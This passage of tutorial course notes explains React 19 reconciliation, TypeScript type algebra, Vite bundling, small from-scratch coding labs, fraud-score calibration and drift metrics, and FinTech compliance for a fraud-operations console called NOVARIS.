- [x] Can explain how **Week 9 (`TailwindCSS + Shadcn -> WebSockets -> ECharts -> SHAP Triage -> Checkout + TanStack Query`)** feeds **Week 10 (`Airflow -> MLflow -> Evidently AI Drift`)** into one self-improving closed loop!
- [x] Verified live via `.\scripts\frontend\verify_day57_react.ps1` (`DAY_57_REACT_VITE_SHELL_VERIFIED`).

---

## 38. Mathematical Foundations of Declarative React 19 UI & Heuristic Tree Reconciliation (`O(n^3)` vs `O(n)`)

### 38.1 Formalizing UI State Machines (`UI = f(S)`) vs Imperative State Mutation

Suppose an operations console owns $k$ independent binary or discrete UI properties (`activeView` with $3$ choices, `density` with $2$ choices, `riskBand` with $3$ choices, `triageDialogOpen` with $2$ choices, etc.).

- **Total Reachable Screen States:**
  $$|\mathcal{S}| = \prod_{i=1}^{k} |S_i| = 3 \times 2 \times 3 \times 2 \times \dots$$
- **Imperative Spaghetti Failure Surface:**  
  If developers imperatively write manual DOM update handlers between *pairs* of states $s_a \to s_b$ (`removeClass`, `appendChild`, `setAttribute`), a screen with $|\mathcal{S}|$ states theoretically requires up to:
  $$|\mathcal{E}_{\text{transitions}}| = |\mathcal{S}| \cdot (|\mathcal{S}| - 1) = \mathcal{O}\left(|\mathcal{S}|^2\right)$$
  hand-maintained transition paths! Miss **one** edge (`REVIEW -> INITIAL_MOUNT` reset button forgot to clear the red border class!), and the screen freezes in a corrupt hybrid state!
- **Declarative Pure Mapping (`React 19`):**  
  We define **one total pure function**:
  $$f : \mathcal{S} \longrightarrow \mathcal{T}_{\text{virtual}}$$
  mapping any state $s \in \mathcal{S}$ uniquely to a Virtual DOM tree $T = f(s)$. Complexity drops from $\mathcal{O}(|\mathcal{S}|^2)$ transition handlers to **$\mathcal{O}(|\mathcal{S}|)$ single rendering rules** — mathematically impossible to desync!

### 38.2 Exact Tree Edit Distance (`Tai 1979`, $\mathcal{O}(n^3)$) vs React Fiber Heuristic (`$\mathcal{O}(n)$`)

Given two ordered labeled trees $T_1$ (`previous Virtual DOM`) and $T_2$ (`next Virtual DOM`) of node counts $|T_1| = n_1$ and $|T_2| = n_2$ (`n = max(n_1, n_2)`):
- The general Tai / Zhang-Shasha minimum-cost edit distance finding arbitrary relabeling, subtree insertion, and cross-branch moves runs in:
  $$T_{\text{Zhang-Shasha}}(n_1, n_2) = \mathcal{O}\left(n_1 \cdot n_2 \cdot \min(\text{depth}(T_1), \text{leaves}(T_1)) \cdot \min(\text{depth}(T_2), \text{leaves}(T_2))\right) \subseteq \mathcal{O}(n^3)$$
  Even worse, on `n = 2,000` dashboard nodes (`n^3 = 8 \times 10^9`), one button click would block JavaScript's single UI thread for multiple seconds!
- **React's Two Empirical UI Heuristics Drop Time to Linear $\mathcal{O}(n)$:**
  1. **Axiom 1 (`Type Identity Disjointness`):** Two elements of distinct component or HTML tag types (`<BlankWorkspaceCanvas />` vs `<VirtualDomProbe />`) almost never share meaningful subtrees. React compares `prevFiber.type === nextElement.type`; if unequal, it tears down the old subtree in $\mathcal{O}(n_{\text{sub}})$ and mounts fresh nodes without wasting quadratic cross-branch searches!
  2. **Axiom 2 (`Keyed Bijection Across Dynamic Lists`):** Across dynamic arrays `[x_1, x_2, ..., x_m]`, developers attach a unique invariant identifier `key` (`slot.id` or `transaction_id`). Using an in-memory `Map<Key, Fiber>` during reconciliation enables **$\mathcal{O}(1)$ hash lookups per row**, reducing full list diffing from $\mathcal{O}(m^2)$ down to **$\mathcal{O}(m)$**!

### 38.3 State Queue Monoid Composition (`setState(prev => ...)` vs Value Overwrite)

Compare two ways to write `triggerMutation` in [`VirtualDomProbe.tsx`](../../../frontend/src/components/VirtualDomProbe.tsx):

| Variant | Code Expression | Two Rapid Clicks Inside One Frame (`c = 1`) | Algebraic Property |
| :--- | :--- | :--- | :--- |
| **Broken Closure Value** | `setCount(count + 1); setCount(count + 1);` | `setCount(2); setCount(2);` $\implies$ **Final `2` (Lost update!)** | Non-composable constant overwrite $K_{c+1} \circ K_{c+1} = K_{c+1}$ |
| **Pure Functional Updater** | `setCount(c => c + 1); setCount(c => c + 1);` | `(c => c + 1)((c => c + 1)(1))` $\implies$ **Final `3` (Exact!)** | **Function Composition Monoid** $(g \circ f)(s) = g(f(s))$ |

Always use functional updaters whenever next state depends mathematically on previous state!

### 38.4 Frame Budget Algebra (`60 Hz` / `120 Hz` Human Motion Thresholds)

Why must JavaScript render + diff + DOM commit complete rapidly?
- Standard `60 Hz` monitor refresh interval: $\Delta t_{60} = \frac{1000\text{ ms}}{60} = \mathbf{16.67\text{ ms}}$ per frame.
- Modern `120 Hz` laptop/ProMotion displays: $\Delta t_{120} = \frac{1000\text{ ms}}{120} = \mathbf{8.33\text{ ms}}$ per frame!
Inside that `8.33 ms` window, the browser must run JavaScript event callbacks (`onClick` / `ws.onmessage`), React's Fiber reconciliation, CSS Style Recalculation, Layout geometry, and GPU Compositing. Our Day 57 Fiber reconciliation pass (`~48` nodes, `~0.15 ms` VDOM diff) consumes **`< 2%` of one `120 Hz` frame budget** — leaving massive headroom for **Day 60 Apache ECharts** and **Day 59 WebSockets**!

---

## 39. React 19 Internals From Zero: Double-Buffered Fiber Trees, Automatic JSX, Lane Bitmasks & Batching

### 39.1 What JSX Really Compiles Into (`Automatic Runtime` vs Old `React.createElement`)

Beginners often assume browsers somehow read HTML inside `.tsx` files. Look at what Vite / `@vitejs/plugin-react` actually emits for one JSX tile in `BlankWorkspaceCanvas.tsx`:
```tsx
// Source TSX we author (`frontend/src/components/BlankWorkspaceCanvas.tsx`):
<div className="nv-stat-tile">
  <span className="nv-stat-label">UI Engine</span>
  <span className="nv-stat-value">React {env.reactVersion}</span>
</div>

// Compiled Browser JavaScript emitted by Vite (`GET /src/components/BlankWorkspaceCanvas.tsx`):
import { jsx as _jsx, jsxs as _jsxs } from "react/jsx-runtime";

_jsxs("div", {
  className: "nv-stat-tile",
  children: [
    _jsx("span", { className: "nv-stat-label", children: "UI Engine" }),
    _jsx("span", { className: "nv-stat-value", children: ["React ", env.reactVersion] })
  ]
});
```
Notice three crucial facts:
1. `_jsx(...)` returns a tiny plain JS object (`$$typeof: Symbol(react.transitional.element)` in React 19 — note that JSON injection from an untrusted API **cannot forge a `Symbol`** in JavaScript, blocking server-injected fake React elements at the parser boundary!).
2. Calling `jsx(...)` does **NOT** create any HTML elements yet—it merely builds the cheap blueprint object!
3. That is why React 17/19 no longer requires `import React from 'react'` at the top of `.tsx` files—the compiler automatically imports `_jsx` from `'react/jsx-runtime'`.

### 39.2 Double Buffering Inside React Fiber (`Current` vs `WorkInProgress`)

Much like 3D graphics engines keep two frame buffers (`front` shown on monitor + `back` currently being drawn) so viewers never see tearing artifacts mid-draw, React 19 maintains **two mirrored Fiber trees** linked via `.alternate`:

```text
  FiberRootNode
       │
       ├── current (Live DOM Tree visible right now)
       │       └── ShellHeader ──► BlankWorkspaceCanvas (stale on click!)
       │              │ `.alternate` pointers (`1-to-1` zero-GC reuse!)
       └── workInProgress (Calculated off-screen during Render Phase)
               └── ShellHeader (BAILED OUT -> props unchanged!)
               └── VirtualDomProbe (re-rendered -> diff flags attached!)
```

When the Render Phase finishes cleanly:
1. React walks strictly the flagged nodes (`subtreeFlags` bitmask tells Commit whether a branch has `0` dirty nodes -> **skip entire subtree in $\mathcal{O}(1)$**!).
2. Writes minimal DOM patches synchronously (`textContent`, attributes).
3. Swaps `root.current = finishedWork` atomically!

### 39.3 Concurrent Lane Bitmasks (`31`-Bit Integer Priority Scheduling)

React 19 schedules urgency using 31-bit integer bitmasks (`Lanes`) evaluated via single-cycle CPU bitwise AND/OR instructions:
- `SyncLane = 0b000...0001`: Direct discrete clicks (`Tab switch`, `Confirm Fraud` triage click -> must paint immediately!).
- `InputContinuousLane = 0b000...0100`: Continuous mouse drags, chart crosshairs (`Day 60 ECharts hover`).
- `DefaultLane = 0b001...0000`: Network arrival (`Day 64 TanStack Query` / `WebSocket` background row batch).
- `TransitionLane`: Non-urgent filtering/sorting where urgent typing inside a search input preempts heavy list re-rendering (`useTransition`) cleanly without frozen keystrokes!

---

## 40. TypeScript 7 Compiler Pipeline & Type Algebra (`Sum |`, `Product &`, Top/Bottom Lattice & Erasure)

### 40.1 Discrete Mathematics of TypeScript Types (`Algebraic Data Types`)

Think of any TypeScript type $T$ rigorously as the **mathematical set of valid runtime values** inhabiting $T$, whose **cardinality** $|T|$ counts distinct allowed states:

| Construct | TypeScript Example in `types/shell.ts` | Set / Algebraic Equivalent | Exact Cardinality |
| :--- | :--- | :--- | :---: |
| **Literal Singleton** | `'canvas'` | Singleton set $\{\text{"canvas"}\}$ | $1$ |
| **Boolean** | `boolean` (`isStrictDevMode`) | $\{\text{true}, \text{false}\}$ | $2$ |
| **Sum Type (Union `\|`)** | `type ShellViewMode = 'canvas' \| 'vdom-probe' \| 'blueprint'` | Disjoint union $A \sqcup B \sqcup C$ | $1 + 1 + 1 = 3$ |
| **Product Type (`interface`)** | `{ view: ShellViewMode; density: ShellDensity }` | Cartesian product $A \times B$ | $3 \times 2 = 6$ valid UI combinations! |
| **Bottom Type (`never`)** | Unreachable exhaustiveness guard | Empty set $\emptyset$ | $0$ |
| **Top Type (`unknown`)** | Unvalidated JSON from network socket | Universal set $\mathcal{U}$ (requires narrowing before use!) | $\infty$ |

**Why FinTech Engineering Loves Tight Algebraic Sum Types:**  
Compare representing payment verdicts as `string` ($|\text{string}| = \infty$ invalid typos like `"approve"`, `"Cleared"`, `"declined"`) versus `type Verdict = 'CLEARED' | 'REVIEW' | 'DECLINED'` ($|\text{Verdict}| = 3$). You physically shrink invalid system states down toward **zero** at compile time!

### 40.2 Type Soundness Lattice & Why `any` Must Never Enter Financial Modules

```text
           unknown (Top Type ⊤ — safe: MUST narrow with typeof/schema before touching!)
          /       \
     string       number       { id: string; ... }
      /   \           |
  'canvas' 'blueprint' ...
      \       /       /
        never (Bottom Type ⊥ — unreachable!)
```
In contrast, TypeScript's escape hatch **`any` breaks the entire lattice** by simultaneously acting as supertype AND subtype of everything—silently disabling all type checks around it. NOVARIS enables `"strict": true` (`noImplicitAny`), forbidding implicit `any` across every frontend file!

### 40.3 Inside TypeScript 7's 5-Stage Compiler Pipeline & Why `TS5102` Removed `baseUrl`

When you execute `npm run typecheck` (`tsc -b --noEmit`), TypeScript executes **5 distinct compiler phases**:
1. **Scanner (Lexer):** Converts raw UTF-8 characters (`export type ShellDensity = ...`) into tokens (`ExportKeyword`, `TypeKeyword`, `Identifier`).
2. **Parser:** Constructs an immutable Abstract Syntax Tree (**AST**) representing exact grammar structure.
3. **Binder:** Populates symbol tables & control-flow graphs (`CFG`) tracking where variables get narrowed (`if (!rootContainer) throw ...`).
4. **Type Checker:** Traverses AST + CFG solving structural compatibility (`does VirtualDomProbeProps match arguments passed in App.tsx?`) across both `tsconfig.app.json` and `tsconfig.node.json`.
5. **Emitter (Disabled by `--noEmit`):** Vite handles `.tsx -> .js` stripping separately via **Oxc** (`noEmit: true` keeps clean separation of responsibilities!).

And why did **TypeScript `7.1.2`** reject `"baseUrl": "."` with **`TS5102: Option 'baseUrl' has been removed`**? Historically, `baseUrl` caused non-standard bare imports (`import 'components/Button'`) to resolve ambiguously differently from standard Node.js/ESM resolution. Removing `baseUrl` and resolving `"paths": { "@/*": ["./src/*"] }` directly relative to the config directory guarantees cleaner, faster, unambiguous resolution aligned with native bundlers like Vite!

---

## 41. Vite 8 Graph Theory & Build Physics (`ESM DAG`, Cache-Hit Ratio `93.68%`, SSA Tree-Shaking & SOP Proxy)

### 41.1 ES Module Import Graph (`Directed Acyclic Graph` + Circular Initialization Hazard)

Every `import ... from '...'` statement defines a directed dependency edge inside our codebase:
```text
main.tsx ──► App.tsx ──► ShellHeader.tsx        ──► (type-only) shell.ts
                   ├──► BlankWorkspaceCanvas.tsx──► environment.ts ──► react
                   ├──► VirtualDomProbe.tsx
                   └──► ArchitectureBlueprintPane.tsx
```
Because TypeScript enforces `verbatimModuleSyntax` (`import type` stripped at compile time), **zero runtime edges point upward or form cycles** — our app module graph is strictly a **Directed Acyclic Graph (`DAG`)**, guaranteeing deterministic top-down module evaluation in ESM without `ReferenceError: Cannot access '...' before initialization` Temporal Dead Zone crashes!

### 41.2 Content-Hashed Static Caching Mathematics (`93.68%` Bandwidth Saved Across Deploys)

Look at the exact Vite `dist/` production manifest measured live on Day 57:
- `react-vendor-BiUY56GW.js`: $67.92\text{ kB}$ gzipped
- `index-DsfWu_4G.js`: $4.58\text{ kB}$ gzipped
- `index-BisFhF9h.css`: $2.72\text{ kB}$ gzipped

Wait: total JavaScript bytes $= 67.92 + 4.58 = 72.50\text{ kB}$. Suppose over **Week 9 (`Days 58–64`)**, engineers push **20 consecutive UI updates** while `react` stays pinned at `19.3.1`:
- **Naive Single-Bundle Strategy (All code in 1 `app-[hash].js`):**  
  $20 \times 72.50\text{ kB} = \mathbf{1,450\text{ kB}}$ downloaded per analyst!
- **NOVARIS `manualChunks` (`react-vendor` Split) Strategy:**  
  Download `react-vendor` **once** ($67.92\text{ kB}$) + `20` tiny app diffs ($\approx 20 \times 4.58\text{ kB} = 91.6\text{ kB}$) $= \mathbf{159.52\text{ kB}}$ total — an **`89.0%` cumulative transfer reduction**, with **`93.68%`** of JavaScript bytes staying pinned cleanly in browser HTTP cache per deploy!

### 41.3 How Dead-Code Elimination (`Tree Shaking`) Works via Static Single Assignment (`SSA`)

Because ES Modules use **static top-level `import { getShellEnvironmentConfig }`** (rather than dynamic Node `require(variable)`!), Vite/Rolldown builds a static **reachability graph** starting at `main.tsx`. Any helper exported by a utility library (e.g., 80 unused helper functions inside a future date or charting library) that has zero incoming live call edges AND zero module-level side effects is cleanly stripped before writing minified `.js` chunks!

---

## 42. DIY From-Scratch Practical Coding Labs (`35`-Line Virtual DOM Engine, TS Financial Math & Bundlerless ESM)

Nothing cements engineering mastery better than building miniature versions **without magic libraries** so you see every mechanism clearly!

### Lab 1 — Build a Working 35-Line Pure JavaScript Virtual DOM + Diff Engine From Scratch (`No React Needed`)

Save or inspect this tiny self-contained algorithm demonstrating the exact idea powering React 19's `VirtualDomProbe`:
```javascript
// 1. Minimal Virtual Element Constructor (what React's `_jsx` produces!):
function h(type, props, ...children) {
  return { type, props: props || {}, children };
}

// 2. Render a Virtual Tree into a real DOM node (initial mount):
function createDomNode(vnode) {
  if (typeof vnode === 'string' || typeof vnode === 'number') {
    return document.createTextNode(String(vnode));
  }
  const el = document.createElement(vnode.type);
  for (const [k, v] of Object.entries(vnode.props)) {
    el.setAttribute(k, v);
  }
  for (const child of vnode.children) {
    el.appendChild(createDomNode(child));
  }
  return el;
}

// 3. Minimal Recursive Tree Diff (`patch` touches ONLY changed nodes!):
function patchDom(parentEl, oldVNode, newVNode, childIndex = 0) {
  const existingNode = parentEl.childNodes[childIndex];
  if (!oldVNode) {
    parentEl.appendChild(createDomNode(newVNode));
  } else if (!newVNode) {
    parentEl.removeChild(existingNode);
  } else if (typeof oldVNode !== typeof newVNode ||
             (typeof newVNode !== 'object' && oldVNode !== newVNode)) {
    // ONLY leaf text changed -> replace strictly this text node (`header` untouched!):
    parentEl.replaceChild(createDomNode(newVNode), existingNode);
  } else if (oldVNode.type !== newVNode.type) {
    parentEl.replaceChild(createDomNode(newVNode), existingNode);
  } else {
    // Same tag type (`<div>`) -> recurse down children linearly O(n)!
    const maxLen = Math.max(oldVNode.children.length, newVNode.children.length);
    for (let i = 0; i < maxLen; i++) {
      patchDom(existingNode, oldVNode.children[i], newVNode.children[i], i);
    }
  }
}

// Example Trace:
// const tree1 = h('div', {}, h('header', {}, 'NOVARIS'), h('span', {}, 'Cycle #1'));
// const tree2 = h('div', {}, h('header', {}, 'NOVARIS'), h('span', {}, 'Cycle #2'));
// patchDom(root, tree1, tree2) -> Sees 'NOVARIS' === 'NOVARIS' (0 DOM writes!),
// strictly updates ONLY 'Cycle #1' -> 'Cycle #2'!
```

### Lab 2 — Financial Type-Level Safety Exercise (`Preventing Dollar/Cent Mixing in TypeScript`)

Try pasting mentally or testing in TypeScript why branded numeric types (`IntegerCents`) catch currency mixing at compile time:
```typescript
// Nominal Branding Pattern (`0` runtime overhead, infinite financial safety):
type Cents = number & { readonly __unit: 'USD_CENTS' };

function toCents(rawInteger: number): Cents {
  if (!Number.isInteger(rawInteger) || rawInteger < 0) {
    throw new RangeError(`Expected non-negative integer cents, got ${rawInteger}`);
  }
  return rawInteger as Cents;
}

function addLedgerAmounts(a: Cents, b: Cents): Cents {
  return (a + b) as Cents;
}
// addLedgerAmounts(toCents(5000), 12.99) -> Compile Error! Cannot accidentally add raw float dollars!
```

### Lab 3 — Pure Browser Native ESM Demo (`Zero Vite, Zero Node Needed`)

To see why Chrome natively supports `<script type="module">` (which Vite turbocharges for `.tsx`), notice any browser runs:
```html
<script type="module">
  // Modern browsers fetch ES modules directly over HTTP in strict mode (`use strict` implied):
  export const policy = (score) => (score >= 70 ? 'DECLINED' : score >= 30 ? 'REVIEW' : 'CLEARED');
  console.log('Calibrated Day 54 Band:', policy(54));
</script>
```
**Why do we still need Vite?** Because browsers reject TypeScript `: number` syntax and `<VirtualDomProbe />` JSX tags (`SyntaxError: Unexpected token '<'`)—Vite strips TS + compiles JSX on the fly in milliseconds while keeping that native ESM module delivery intact!

---

## 43. Data Science & ML Telemetry Foundations Surfaced by the NOVARIS Operations Console (`0-30/30-70/70-100`, `SHAP`, Quantiles & Ring Buffers)

Even though **Day 57** creates the frontend project shell, **NOVARIS's frontend does not display generic blog posts—it displays real-time Machine Learning & Financial Risk telemetry**. Every frontend engineer working on NOVARIS (and every ML engineer building Phase 5) must understand the exact **data-science math behind the numbers our React components will render**:

### 43.1 Calibrated Probability Logits, Sigmoid Transformation & Bayes Risk Bands (`VirtualDomProbe.tsx`)

Look inside [`VirtualDomProbe.tsx`](../../../frontend/src/components/VirtualDomProbe.tsx#L39-L47):
```ts
function bandForScore(score: number): 'CLEARED' | 'REVIEW' | 'DECLINED' {
  if (score >= 70) return 'DECLINED';
  if (score >= 30) return 'REVIEW';
  return 'CLEARED';
}
```
Where do integer scores `0..100` (`12`, `54`, `89`) actually come from in `services/fraud-ml` (`Day 54`)?
1. **Ensemble Tree Sum (Raw Margin / Log-Odds $z$):**  
   XGBoost evaluates $T$ boosted decision trees cleanly inside C++ ONNX Runtime:
   $$z(x) = \phi_0 + \sum_{t=1}^{T} f_t(x)$$
2. **Logistic Sigmoid Calibration ($p \in (0, 1)$):**
   $$\hat{p}(y = 1 \mid x) = \sigma(z) = \frac{1}{1 + e^{-z(x)}}$$
   And integer UI score $= \text{round}(100 \cdot \hat{p}) \in [0, 100]$.
3. **Bayes Minimum-Expected-Cost Thresholds (`Chow 1970 Reject Option`):**  
   Let $C_{\text{FN}} = \$120$ (missed fraud chargeback), $C_{\text{FP}} = \$60$ (false decline customer insult), and $C_{\text{rev}} = \$18$ (cost of human fraud analyst review inside **Day 61's Triage UI**):
   - Auto-Clear optimal when $C_{\text{FN}} \cdot p \le C_{\text{rev}} \implies p \le \frac{18}{120} = 0.15$ (calibrated operationally in NOVARIS to score `< 30` with safety headroom).
   - Auto-Decline optimal when $C_{\text{FP}} \cdot (1 - p) \le C_{\text{rev}} \implies p \ge 1 - \frac{18}{60} = 0.70$ (**`>= 70` `DECLINED`!**).
   - **Reject Region (`[30, 70)` `REVIEW`):** Uncertain payments route directly to our **React Analyst Triage Queue (`Day 61`)**!

### 43.2 Why Mean Latency Lies in Ops Dashboards (`Quantile Estimation & P99 Tail Physics`)

When **Day 60 (Apache ECharts Ops Dashboard)** plots backend scoring telemetry, why must React visualize **$P_{50}$ (median), $P_{95}$, and $P_{99}$** rather than plain average latency $\bar{L} = \frac{1}{N}\sum L_i$?
- Suppose `99` checkouts complete in `2.0 ms`, and `1` GC/cold outlier takes `180.0 ms`:
  - **Misleading Mean:** $\frac{99(2.0) + 180.0}{100} = 3.78\text{ ms}$ (*looks awesome, hides disaster!*).
  - **Truthful Empirical Quantile ($P_{99}$):** Sort `[2.0, ..., 2.0, 180.0]` $\implies \mathbf{P_{99} = 180.0\text{ ms}}$ (**violates `< 12ms` SLA immediately!**).
- Mathematically, for sorted window samples $L_{(1)} \le L_{(2)} \le \dots \le L_{(N)}$, the $q$-th empirical percentile uses linear interpolation at continuous rank $r = q \cdot (N - 1) + 1$:
  $$P_q = L_{(\lfloor r \rfloor)} + (r - \lfloor r \rfloor)\left(L_{(\lceil r \rceil)} - L_{(\lfloor r \rfloor)}\right)$$

### 43.3 Streaming UI Memory Protection (`Fixed-Capacity O(1) Ring Buffer` vs Unbounded React Arrays)

Think carefully about browser RAM when **Day 59–60** streams WebSocket events into Chrome:
- If you naively write `setEvents(prev => [...prev, newEvent])` at `50` events/sec, after just `1` hour React holds `180,000` objects, Vite/V8 GC pauses freeze scrolling, and Chrome crashes with **`Aw, Snap! Out of Memory`**!
- **Engineering Rule (`Ring / Bounded FIFO Slice`):** Maintain a strictly bounded window (e.g., last $W = 200$ live events in table state, pushing new timestamps at fixed array capacity). Memory stays constant $\mathcal{O}(W)$ forever (`0` leaks across `24/7` SOC monitor wallboards!).

### 43.4 Game-Theoretic `TreeSHAP` Intuition for UI Design (`Section 31 Math Link`)

Every human reviewer has `15–30` seconds per flagged case (`[30, 70)`). Showing `37` raw standardized numbers (`V14 = -6.59, V12 = -4.21, hour_cos = 0.99`) paralyzes human cognition. Displaying **sorted top-|$\phi_j$| SHAP risk drivers** leverages **exact cooperative game theory (`Shapley 1953`)**:
$$\phi_j(v) = \sum_{S \subseteq F \setminus \{j\}} \frac{|S|!(|F| - |S| - 1)!}{|F|!} \Big[v(S \cup \{j\}) - v(S)\Big]$$
guarantees **Local Accuracy / Efficiency**:
$$\phi_0 + \sum_{j=1}^{37} \phi_j(x) = z(x) \qquad \text{(every single log-odds point accounted for cleanly!)}$$
That means when Day 61 renders an **Apache ECharts waterfall**, the top `5` red/green bars visually explain *both* **why** the model flagged the card AND **how strongly** each feature moved the risk margin!

---

## 44. Statistical Drift & Automated MLOps Mathematics (`PSI`, `KS`, `Wasserstein-1`, Label Delay & Challenger Gates)

When **Week 10 (`Days 65–70`)** attaches behind **Week 9's React console**, three critical quantitative equations keep NOVARIS's fraud model alive:

### 44.1 Why Human Triage Solves the FinTech "Label Delay" Crisis
In e-commerce payments, a legitimate shopper doesn't discover stolen-card charges until inspecting a monthly statement—often **`30 to 60 days` after fraud happened**! Training a classifier strictly on stale chargebacks creates a `60-day` blind spot (`attackers exploit zero-day scripts for 2 months unchecked`).
- Every time an analyst resolves a `[30, 70)` case inside **Day 61's React Triage UI**, PostgreSQL records a **verified same-day label (`CONFIRMED_FRAUD` or `FALSE_POSITIVE`) inside `fraud_reviews`**!
- **Result:** Feedback lag shrinks from `30–60 days` down to **`< 24 hours`** when **Day 66's Airflow DAG** runs nightly!

### 44.2 Mathematical Comparison of Three Evidently AI (`Day 68`) Drift Distances

| Drift Metric | Exact Formula | Best Statistical Strength | Alerting Threshold |
| :--- | :--- | :--- | :---: |
| **Population Stability Index (`PSI`)** | $\sum_{b=1}^{B} (p_b^{\text{live}} - p_b^{\text{ref}}) \ln\left(\frac{p_b^{\text{live}}}{p_b^{\text{ref}}}\right)$ | Symmetric quantile binning; intuitive FinTech credit-risk standard across skewed features like `amount` | `>= 0.25` (Severe) |
| **Kolmogorov-Smirnov (`KS`)** | $\sup_{x} \|F_{\text{live}}(x) - F_{\text{ref}}(x)\|$ | Non-parametric (`zero Gaussian assumptions!`); exact asymptotic p-value detecting median & shape shifts | `p < 0.05` |
| **Wasserstein-1 (Earth Mover's)** | $\int_{-\infty}^{+\infty} \|F_{\text{live}}(x) - F_{\text{ref}}(x)\|\,dx$ | Smooth magnitude distance measured in real feature units (`+$180` mean shift even when distributions stop overlapping — where `KL`/`PSI` blow up cleanly!) | Normalized `> 0.1` |

### 44.3 Safe Challenger-vs-Champion Promotion Gate (`Day 67–69 MLflow + Airflow`)

An automated nightly pipeline must NEVER blindly overwrite `Production` with a corrupted model (e.g., if `fraud_reviews` temporarily had corrupted labels!). **Day 67 (`MLflow`) + Day 69 (`Full Loop`)** enforce a strict multi-metric promotion inequality:
$$\text{Promote}(M_{\text{cand}}) \iff \Big(\text{PR-AUC}(M_{\text{cand}}) \ge \text{PR-AUC}(M_{\text{champ}}) - \epsilon_{\text{tol}}\Big) \;\land\; \Big(\max |p_{\text{ort}} - p_{\text{xgb}}| \le 10^{-5}\Big) \;\land\; \Big(\text{ONNX } P_{99} < 12.0\text{ ms}\Big)$$
Only after clearing accuracy, numerical export parity, AND sub-12ms latency does `MLflow` flip `Production` alias cleanly!

---

## 45. FinTech Domain Knowledge & Compliance Guide (`Auth -> Settlement -> Chargeback`, `CNP` Attacks, `PCI-DSS` Masking)

To engineer top-notch FinTech UI/ML software (`Days 57–70`), you need the **real payment-rail vocabulary**:

```text
  1. AUTHORIZATION (Real-Time < 200ms — NOVARIS Gateway + Fraud-ML :8080/:8090)
     └─ Cardholder taps Checkout -> Check JWT, Balance, Fraud Score (0-30/30-70/70-100)
          ├─ DECLINED (>=70): Blocked immediately before funds move!
          ├─ REVIEW (30-69): Held / routed to Day 61 Analyst Triage Queue
          └─ CLEARED (<30): Hold placed cleanly, journal debited/credited via OCC + Redlock
  2. CLEARING & SETTLEMENT (Async Kafka Worker `services/settlement`)
     └─ Immutable double-entry ledger finalizes Sum(Debits) == Sum(Credits)
  3. DISPUTE / CHARGEBACK (30-90 Days Later Without Proactive Fraud Triage!)
     └─ Issuer reverses funds + charges merchant ~$15-$100 penalty fee if fraud slipped past step 1!
```

### Critical FinTech UI Security & Compliance Rules Embedded Into NOVARIS:
1. **PCI-DSS Cardholder Data Scope Reduction:** Browser memory (`React state`, `TanStack Query cache`, `localStorage`, `browser URL params`) MUST **NEVER** store raw 16-digit PANs, CVV codes, or unmasked banking secrets—only opaque IDs (`transaction_id`, `account_id`, last-4 masked tokens) and SHAP attributions flow into React!
2. **Audit Trail & Non-Repudiation:** Every time an analyst adjudicates a case in Week 9, backend audit tables record `analyst_id`, `timestamp`, `verdict`, and `previous_score` immutably (`append-only` philosophy matching Phase 1's `journal_entries`).
3. **Maker-Checker Segregation (`Dual Control`):** High-value threshold edits (`e.g. moving auto-decline cutoff 70 -> 90`) in banking production require secondary confirmation + automated regression tests rather than silent unlogged clicks.

---

## 46. Annotated End-to-End File-by-File Deep Reference (`index.html -> main.tsx -> App.tsx -> Components -> Vitest`)

Here is the complete execution trace of **every millisecond from clicking `http://127.0.0.1:5173/` to passing `Vitest 5/5`**:

| Step | Exact File Triggered | What Happens Inside Browser / Vite / Node | Failure Prevented |
| :---: | :--- | :--- | :--- |
| **1** | [`index.html`](../../../frontend/index.html) | Browser receives minimal HTML5 shell (`1.97 kB` built / `< 1 kB` dev), renders empty `#root`, loads inline SVG icon (`0` `404`s), & requests ES Module `/src/main.tsx`. | Blocks legacy script-tag global namespace pollution. |
| **2** | [`src/main.tsx`](../../../frontend/src/main.tsx) | Imports `tokens.css` -> `shell.css` in strict cascade order, asserts `document.getElementById('root')` non-null, calls React 19 `createRoot` wrapped in `<StrictMode>`. | Catches missing DOM mounts + double-invokes dev renders to expose side effects before Day 59 WS. |
| **3** | [`src/config/environment.ts`](../../../frontend/src/config/environment.ts) | Reads `react@19.3.1` runtime version + frozen same-origin dev proxy URLs (`/api/gateway`, `/api/fraud`, `/ws`) + `6` Week 9 capability slots. | Prevents CORS failures + eliminates fake hardcoded dollar mock arrays. |
| **4** | [`src/App.tsx`](../../../frontend/src/App.tsx) | Owns pure declarative UI state (`activeView`, `density`) and renders `<ShellHeader />`, `<main>` active tab view, & `<footer>`. | Keeps `<ShellHeader>` mounted identically across workspace tab switches (`O(1)` header diff!). |
| **5** | [`src/components/BlankWorkspaceCanvas.tsx`](../../../frontend/src/components/BlankWorkspaceCanvas.tsx) | Displays Day 57 Milestone Hero Card + Runtime Specs + `6` semantic `DAY 57..64` slot cards keyed by `slot.id`. | Guarantees stable list keys & zero-mock transparency. |
| **6** | [`src/components/VirtualDomProbe.tsx`](../../../frontend/src/components/VirtualDomProbe.tsx) | Interactive `UI = f(state)` lab computing calibrated `'CLEARED' \| 'REVIEW' \| 'DECLINED'` bands deterministically from `simulatedRiskScore`. | Eliminates redundant synced state & stale closure counter drops. |
| **7** | [`tests/App.test.tsx`](../../../frontend/tests/App.test.tsx) | Executes `5` JSDOM assertions verifying blank shell, all `6` slots, `<header>` DOM object persistence (`toBe(headerBefore)`), density switch, & frozen config (`176ms`). | Catches accidental unmounts, broken ARIA tabs, or TypeScript leaks automatically. |

---

## 47. Twelve Solved Principal Troubleshooting & Frontend Architecture Case Studies (`S1–S12`)

1. **Case S1 (`TS5102` on Day 57 Clean Install):** *`tsc -b --noEmit` throws `Option 'baseUrl' has been removed` on TypeScript 7.1.2.*  
   -> **Diagnosis:** TS 7 removed legacy `baseUrl`. Remove `"baseUrl": "."` cleanly while retaining `"paths": { "@/*": ["./src/*"] }` relative to `tsconfig.app.json`.
2. **Case S2 (`Header Flickers When Score Updates Live`):** *Every WebSocket tick remounts the top navigation bar!*  
   -> **Diagnosis:** Moving volatile WebSocket state **down** into leaf feed/probe components (just as `VirtualDomProbe` holds `useState` locally instead of passing props around unnecessarily) + stable sibling Fiber trees keeps `<ShellHeader />` untouched!
3. **Case S3 (`Vitest Passes Locally, Fails on Windows IPv4 Probe`):** *`Invoke-WebRequest http://127.0.0.1:15173` gets `Connection Refused` while `http://localhost:15173` works.*  
   -> **Diagnosis:** Node defaulted to IPv6 `[::1]`. Always bind `--host 127.0.0.1` explicitly in `package.json`, `vite.config.ts`, & `verify_day57_react.ps1`!
